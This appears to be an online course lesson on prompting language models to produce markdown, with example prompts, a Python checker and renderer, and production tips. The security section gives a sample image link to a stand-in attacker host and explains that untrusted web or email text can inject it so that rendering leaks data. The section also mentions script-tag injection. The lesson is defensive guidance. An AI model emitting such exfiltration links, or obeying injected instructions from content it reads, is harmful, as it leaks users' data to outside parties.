# Markdown Generation

*AI Engineer › Prompting & APIs › Structured Outputs* · Full Access

Source: https://algorithmxlr8.io/ai/engineering/home/prompting-apis/markdown-generation

The previous lessons covered JSON and XML both structured for machines to parse. This lesson covers markdown generation a different kind of structure: formatting aimed at making content clear and readable for human readers.

![A plain unformatted text response requested as markdown instead resulting in readable well-formatted content for humans](../images/markdown-generation/1785881099670-31586539.png)

*This is exactly what markdown generation does: turning plain text into clearly formatted readable content using headings lists and emphasis.*

---

## 1. Introduction

### 1.1 What is it?

Markdown generation means prompting a model to format its response using markdown syntax like headings bulleted lists bold text and code blocks for clearer human readability.

### 1.2 Why does it exist?

Markdown generation exists because a plain unformatted wall of text is hard for a human reader to scan. The same content organised with headings and short lists lets the reader jump straight to the part they need.

Markdown is a good fit for language models because it is plain text. The model only has to produce ordinary characters such as # and * and the app decides how to show them. If the app cannot render markdown the text is still readable as it is.

### 1.3 Why should you learn it?

Markdown is the default display format of most chat products and documentation tools. Almost every user facing AI feature you build will either show markdown or need to strip it out. Knowing how to ask for exactly the markdown you want and how to check and render it safely is an everyday skill.

---

## 2. Real-World Story & Problem It Solves

### 2.1 Real-life example

> 💡 **Real-life example**
> 
> A well-organized document with clear headings bullet points and bolded key terms is much easier to skim and understand than the same content as one dense unbroken paragraph. Markdown generation brings that same visual clarity to a model's response.

### 2.2 Business problem

> 💡 **Business problem**
> 
> A team's AI-generated documentation was hard for users to scan since it came back as plain paragraphs. Requesting markdown formatting with headings and bullet points made the same content far more usable.

### 2.3 Why this concept is needed

> 💡 **Why this concept is needed**
> 
> JSON generation and XML generation covered earlier in this module both target machine parsing. Markdown generation fills the parallel need for content specifically meant to be read by a person.

---

## 3. Core Concepts

### 3.1 Key terminology

| Term | Meaning |
|---|---|
| Markdown | A lightweight plain text syntax for headings lists emphasis links tables and code |
| Rendering | Converting markdown syntax into formatted display such as HTML on a web page |
| Heading level | How prominent a section title is. # is level 1 and ### is level 3 |
| GitHub Flavoured Markdown (GFM) | A widely used markdown dialect that adds tables task lists and strikethrough to the basic syntax |
| Fenced code block | Code placed between two lines of three backticks with an optional language name such as ```python |
| Sanitising | Removing unsafe HTML or links from rendered output before showing it to a user |

### 3.2 Fundamental principles

JSON or XML are structured for machines to parse programmatically. Markdown is structured for humans to read comfortably.

![JSON or XML being structured for machines to parse programmatically compared with markdown being structured for humans to read comfortably](../images/markdown-generation/1785881102033-931329510.png)

*This comparison shows exactly why markdown serves a different purpose than JSON or XML: readability for people not parsing for code.*

### 3.3 Important components

- Headings organizing content into clear scannable sections.
- Lists breaking out multiple related points for easy scanning.
- Emphasis like bold or italics highlighting important terms or phrases.

---

## 4. How It Works

### 4.1 Step-by-step workflow

> 💡 **Step-by-step workflow**
> 
> - Decide how content should be visually organized.
> - Request markdown elements like headings lists and bold.
> - The model generates content using markdown syntax.
> - The rendered output is clear and well-organized for readers.

### 4.2 Internal processing

Chat models have seen a huge amount of markdown during training from sources like README files documentation and forum answers. After instruction tuning many chat models use markdown by default even when you do not ask for it. So in practice you are usually controlling markdown rather than switching it on.

That control comes from the system prompt or instructions. You can tell the model which elements to use which to avoid and how long each part should be. The model then writes plain characters such as ## and ** and your app passes that text to a markdown renderer. When the response is streamed the renderer receives half finished markdown such as an open code fence so good chat interfaces re render the whole message as each chunk arrives.

![Deciding how content should be organized requesting markdown elements model generating content using markdown syntax rendered output clear and well-organized for readers](../images/markdown-generation/1785881104114-836545371.png)

*This flow is exactly the practical process behind getting a model's output into clean readable human-friendly formatting.*

### 4.3 Data flow

The table below shows the elements you will request most often and the raw text the model actually produces for each one.

| Element | Raw markdown | Use it for |
|---|---|---|
| Heading | ## Setup steps | Splitting a long answer into sections |
| Bullet list | - item | Unordered points |
| Numbered list | 1. step | Steps that must happen in order |
| Bold | **important** | One or two key terms per section |
| Inline code | `pip install mcp` | Commands file names and function names |
| Fenced code block | ```python ... ``` | Multi line code with a language tag for highlighting |
| Table | \| a \| b \| | Comparing items across the same columns |
| Link | [text](https://...) | Pointing to a source |

![Common markdown elements including headings for section structure bulleted or numbered lists and bold italics and code formatting](../images/markdown-generation/1785881106363-303422983.png)

*Knowing these common elements is exactly what lets you request precisely the visual structure a piece of content needs.*

---

## 5. Architecture & System Design

### 5.1 Architecture diagram

An application displaying content to a human reader requests markdown formatting in the prompt. The model generates content using headings lists and emphasis and a rendering layer displays clean readable formatted content.

![An application displaying content to a human reader prompt requesting markdown formatting model generating content using headings lists and emphasis rendering layer displaying clean readable content](../images/markdown-generation/1785881108064-479214296.png)

*This end-to-end view is exactly how markdown generation fits into a real user-facing application from prompt to rendered display.*

### 5.2 Component interaction

- The next lesson covers schema-based outputs enforcing a precise structure through a formal schema.
- This connects directly to output format covered in an earlier module as a specific human-readable implementation of that broader idea.
- It also connects to response formatting covered later in this module extending markdown formatting with more general formatting control.

### 5.3 Scalability considerations

Markdown formatting adds only a small amount of extra syntax compared to plain text keeping its cost impact minimal even at high request volumes.

### 5.4 Where it fits in production

Production applications displaying AI-generated content to users like chat interfaces or documentation tools commonly render markdown by default.

---

## 6. Examples

### 6.1 Beginner example

Ask for a bolded key term and a short bulleted list rather than one plain paragraph. A prompt like the one below is enough for a short answer in a chat window.

```text
Explain what an API rate limit is in under 80 words.
Format: one sentence of explanation, then 3 bullet points.
Put the term rate limit in bold the first time it appears.
No headings.
```

### 6.2 Intermediate example

For a longer answer ask for a fixed section layout. Giving the exact headings makes every response follow the same shape so users learn where to look. This is common for support bots and internal knowledge tools.

```text
Write a troubleshooting guide for a failed UPI payment.
Use exactly these level 2 headings in this order:
## What happened
## What to check
## When to contact the bank
Under What to check use a numbered list.
Put any app setting names in inline code.
Keep the whole answer under 250 words.
```

### 6.3 Real-world production example

> 💡 **Real-world production example**
> 
> A documentation tool asks the model to write a README section for each new API endpoint. The prompt fixes the headings (Overview Request Response Errors) and asks for fenced code blocks tagged with a language. A small checker parses the output and rejects any section that is missing a heading or has an untagged code block before it is committed to the docs site.

---

## 7. Code Implementation

### 7.1 Complete implementation

The script below builds a markdown prompt and checks a sample response with markdown-it-py which parses markdown into tokens. It then renders the response to HTML for a web page and converts it into WhatsApp style text. WhatsApp uses single *stars* for bold and has no headings so the same answer often needs a second format.

```python
import re
from markdown_it import MarkdownIt


def build_markdown_prompt(task):
    return (
        f"{task}\n\n"
        "Format your answer in markdown.\n"
        "- Start with one level 2 heading (##) as the title.\n"
        "- Give 3 to 5 bullet points for the key items.\n"
        "- Put the single most important term in bold.\n"
        "- Do not use tables or HTML."
    )


def check_markdown(text):
    tokens = MarkdownIt().parse(text)
    headings = [t.tag for t in tokens if t.type == "heading_open"]
    bullets = sum(1 for t in tokens if t.type == "list_item_open")
    has_bold = any(
        child.type == "strong_open"
        for t in tokens if t.type == "inline"
        for child in (t.children or [])
    )
    return {"headings": headings, "bullets": bullets, "has_bold": has_bold}


def to_whatsapp(text):
    text = re.sub(r"^#{1,6}\s+(.*)$", r"*\1*", text, flags=re.MULTILINE)
    text = re.sub(r"\*\*(.+?)\*\*", r"*\1*", text)
    text = re.sub(r"^- ", "• ", text, flags=re.MULTILINE)
    return text


if __name__ == "__main__":
    prompt = build_markdown_prompt("Explain the key benefits of UPI for small shops.")
    print(prompt)
    print()

    simulated_response = (
        "## Why UPI Helps Small Shops\n\n"
        "- **Instant settlement** into the shop's bank account\n"
        "- No card machine or rental fee needed\n"
        "- A printed QR code is enough to start\n"
    )

    print(check_markdown(simulated_response))
    print()
    print(MarkdownIt().render(simulated_response))
    print(to_whatsapp(simulated_response))

```

Running the file prints the prompt the checker result the HTML and the WhatsApp version.

```text
Explain the key benefits of UPI for small shops.

Format your answer in markdown.
- Start with one level 2 heading (##) as the title.
- Give 3 to 5 bullet points for the key items.
- Put the single most important term in bold.
- Do not use tables or HTML.

{'headings': ['h2'], 'bullets': 3, 'has_bold': True}

<h2>Why UPI Helps Small Shops</h2>
<ul>
<li><strong>Instant settlement</strong> into the shop's bank account</li>
<li>No card machine or rental fee needed</li>
<li>A printed QR code is enough to start</li>
</ul>

*Why UPI Helps Small Shops*

• *Instant settlement* into the shop's bank account
• No card machine or rental fee needed
• A printed QR code is enough to start
```

To get a real response from a model put the same rules in the instructions of an API call. This version uses the OpenAI Responses API and needs an OPENAI_API_KEY environment variable.

```python
from openai import OpenAI

client = OpenAI()

response = client.responses.create(
    model="gpt-5-mini",
    instructions=(
        "Answer in markdown. Use one level 2 heading as the title, "
        "3 to 5 bullet points and bold only for the single most important term. "
        "Do not use tables or raw HTML."
    ),
    input="Explain the key benefits of UPI for small shops.",
)

markdown_text = response.output_text
print(markdown_text)

```

### 7.2 Code explanation

- build_markdown_prompt lists the exact elements wanted: one level 2 heading then 3 to 5 bullets then one bold term and no tables or HTML.
- check_markdown parses the text into tokens and counts headings list items and bold spans. This is more reliable than searching for # with a regex because a # inside a code block is not a heading.
- MarkdownIt().render turns the markdown into HTML that a web page can show.
- to_whatsapp rewrites headings and **bold** into WhatsApp style *bold* and turns dashes into bullet characters.
- The API version moves the formatting rules into instructions so every user message gets the same layout.

### 7.3 Best coding practices

- Be specific about which markdown elements are wanted rather than a vague "format nicely" request.
- Say what to avoid too. Tables and nested lists often break on small mobile screens.
- Ask for a language tag on every fenced code block so syntax highlighting works.
- Confirm your rendering layer actually supports the elements you request. Plain markdown renderers do not support GFM tables unless the table extension is enabled.
- Check the structure in code when the layout matters instead of trusting the prompt alone.

---

## 8. Libraries & Ecosystem

### 8.1 Popular libraries

- Python: markdown-it-py (used above) and Python-Markdown parse and render markdown to HTML.
- JavaScript: markdown-it and remark parse markdown and react-markdown renders it inside React apps.
- Sanitisers such as DOMPurify (browser) or nh3 (Python) remove unsafe HTML from rendered output.
- Syntax highlighters such as Prism or highlight.js colour fenced code blocks by language.

### 8.2 Frameworks

Most chat interface frameworks render markdown by default since it is the most common format for AI-generated conversational content.

### 8.3 Tools

Markdown preview tools let you quickly check how a model's markdown output will actually look once rendered.

### 8.4 When to use each

Use markdown for any content meant to be read directly by a human. Use JSON or XML covered earlier in this module when the output needs to be parsed programmatically instead.

---

## 9. Advantages & Limitations

### 9.1 Benefits

- Markdown makes long or complex content noticeably easier for a human reader to scan and understand.
- It is widely supported across chat interfaces documentation tools and content platforms.

### 9.2 Drawbacks

- Markdown output is not directly machine-parseable in the structured way JSON or XML is.
- Overusing formatting elements can sometimes clutter a response rather than clarify it.

### 9.3 Trade-offs

Markdown generation trades machine-parseability for meaningfully better human readability the right trade-off for user-facing content.

### 9.4 Common mistakes

- Requesting markdown formatting for content that will actually be processed by code not displayed to a human.
- Requesting excessive formatting that clutters rather than clarifies the content.

---

## 10. Best Practices

### 10.1 Industry standards

Industry practice requests markdown formatting by default for any content displayed directly to a human user.

### 10.2 Optimization techniques

Match the requested formatting to the content's actual complexity using headings and lists only where they genuinely aid scanning.

### 10.3 Performance recommendations

Confirm the display layer properly renders every markdown element being requested since unrendered syntax looks messy to a user.

---

## 11. Real Company Usage

### 11.1 OpenAI ChatGPT

ChatGPT renders model output as markdown with headings lists tables and highlighted code blocks. This is why its answers usually arrive already structured.

### 11.2 Anthropic Claude

Claude apps render markdown in chat replies. Anthropic's prompting guidance also suggests telling the model what format you want and notes that the style of your own prompt influences the style of the answer.

### 11.3 Google Gemini

The Gemini app renders markdown responses including tables and code blocks and lets users export answers to Google Docs where that structure is kept as document formatting.

### 11.4 GitHub Copilot Chat

Copilot Chat in editors such as VS Code shows markdown answers with fenced code blocks that can be copied or inserted into a file with one click. The language tag on each block drives that highlighting.

### 11.5 Slack and WhatsApp bots

Slack uses its own mrkdwn format and WhatsApp uses single star bold and underscore italics. Neither shows # headings. Bots that post model output there must convert standard markdown first which is exactly what to_whatsapp in section 7 does.

### 11.6 Production architecture

A typical production setup fixes the markdown rules in the system prompt then checks the structure in code then renders to HTML with a sanitiser and keeps a separate converter for channels such as SMS WhatsApp or Slack.

---

## 12. Hands-on Project

### 12.1 Build a real-world application

Build a small content generator that requests markdown formatting with headings lists and emphasis and displays the rendered result.

### 12.2 Step-by-step implementation

1. Pick a task producing a moderately long response such as a product FAQ.
2. Write instructions that name the exact headings and list types you want.
3. Simulate or generate a markdown response.
4. Run check_markdown on it and print a warning when a required heading is missing.
5. Render it to HTML with markdown-it-py and save it as a .html file to open in a browser.
6. Add a second output that converts the same answer for WhatsApp.

### 12.3 Production-ready approach

A production-ready approach requests markdown formatting for human-facing content pairs it with a proper rendering layer and tests how content actually displays.

---

## 13. Production Tips & Debugging

### 13.1 Common bugs

A common bug is markdown syntax showing up as literal text because the display layer does not actually render markdown.

### 13.2 Debugging techniques

When markdown appears as raw text instead of formatted content confirm the rendering layer is correctly configured to parse and display markdown.

### 13.3 Monitoring

Monitor for unusual or excessive markdown formatting that might clutter responses rather than clarify them.

### 13.4 Logging

Log the raw markdown response alongside the rendered display making formatting issues easy to trace and debug.

### 13.5 Security

Sanitise rendered markdown before showing it because many renderers allow raw HTML. A response that contains a script tag or an onerror attribute can run code in the user's browser if it is inserted without cleaning.

Links and images are a second risk. If a model reads untrusted text such as a web page or an email that text can trick it into writing an image link like ![x](https://evil.example/log?data=...). When the chat app renders the image the browser calls that URL and leaks the data. Allow images only from trusted domains or do not render them at all.

### 13.6 Cost optimization

Markdown formatting adds minimal extra tokens compared to plain text making it a cost-efficient default for human-facing content.

---

## 14. Summary

### 14.1 Key takeaways

- Markdown generation requests formatting like headings lists and emphasis for clearer human readability.
- It serves a different purpose than JSON or XML targeting human readers rather than machine parsing.
- It is widely supported across chat interfaces and documentation tools as the default format for AI-generated content.

### 14.2 Important points to remember

- Request markdown for human-facing content not content meant for programmatic parsing.
- Confirm the display layer actually renders the requested markdown elements.
- Sanitise rendered HTML and restrict links and images.
- The next lesson covers schema-based outputs which enforce a precise structure through a formal schema.

### 14.3 Quick revision

Markdown generation means asking the model for headings lists emphasis and code blocks so a human can scan the answer. Name the exact elements in the instructions then check the structure render it safely and convert it for channels that use a different dialect. The next lesson covers schema-based outputs which enforce a precise structure through a formal schema.

